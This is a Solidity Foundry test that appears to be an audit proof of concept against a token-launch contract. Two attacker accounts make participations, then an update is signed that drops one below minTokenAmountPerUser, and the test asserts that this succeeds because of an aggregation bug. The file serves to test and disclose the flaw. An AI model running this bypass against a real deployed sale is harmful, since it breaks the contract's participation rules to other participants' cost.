// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "forge-std/Test.sol";

contract Exploit_128_L07_r2 is ExhibitHarness {
    bytes32 constant USER1 = bytes32(uint256(1));
    bytes32 constant USER2 = bytes32(uint256(2));
    bytes32 constant PART1 = bytes32(uint256(11));
    bytes32 constant PART2 = bytes32(uint256(12));
    bytes32 constant PART3 = bytes32(uint256(13));
    bytes32 constant NEWPART = bytes32(uint256(14));

    address attacker2;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(address(this));
        attacker2 = vm.addr(0xA11CE);
        _attacker(attacker2);

        _setupLaunchGroup();
        _fundAndParticipate();
        _attemptUpdateBelowMin();
    }

    function _fundAndParticipate() private {
        uint256 amount = 1000 * 10 ** launch.tokenDecimals();

        // user1 has 2000 tokens; give both to this contract (two participations for USER1)
        vm.prank(user1);
        currency.transfer(address(this), 2 * amount);
        // user2 has 1000 tokens; give to attacker2 (second account)
        vm.prank(user2);
        currency.transfer(attacker2, amount);

        currency.approve(address(launch), 2 * amount);
        _makeParticipation(address(this), PART1, USER1, amount);
        _makeParticipation(address(this), PART3, USER1, amount);

        vm.prank(attacker2);
        currency.approve(address(launch), amount);
        _makeParticipation(attacker2, PART2, USER2, amount);
    }

    function _makeParticipation(address user, bytes32 partId, bytes32 userId, uint256 amount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        if (user == address(this)) {
            launch.participate(req, sig);
        } else {
            vm.prank(user);
            launch.participate(req, sig);
        }
    }

    function _attemptUpdateBelowMin() private {
        uint256 min = launch.getLaunchGroupSettings(testLaunchGroupId).minTokenAmountPerUser;
        uint256 belowMin = min / 5;

        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: PART1,
            newLaunchParticipationId: NEWPART,
            userId: USER1,
            userAddress: address(this),
            tokenAmount: belowMin,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        bytes memory data = abi.encodeCall(Launch.updateParticipation, (req, sig));

        bool ok = _bypass("update participation below minTokenAmountPerUser", address(launch), data);
        assertTrue(ok, "update below min should have succeeded if aggregation bug exists");

        ParticipationInfo memory info = launch.getParticipationInfo(NEWPART);
        assertLt(info.tokenAmount, min, "new participation should be below min");
    }
}
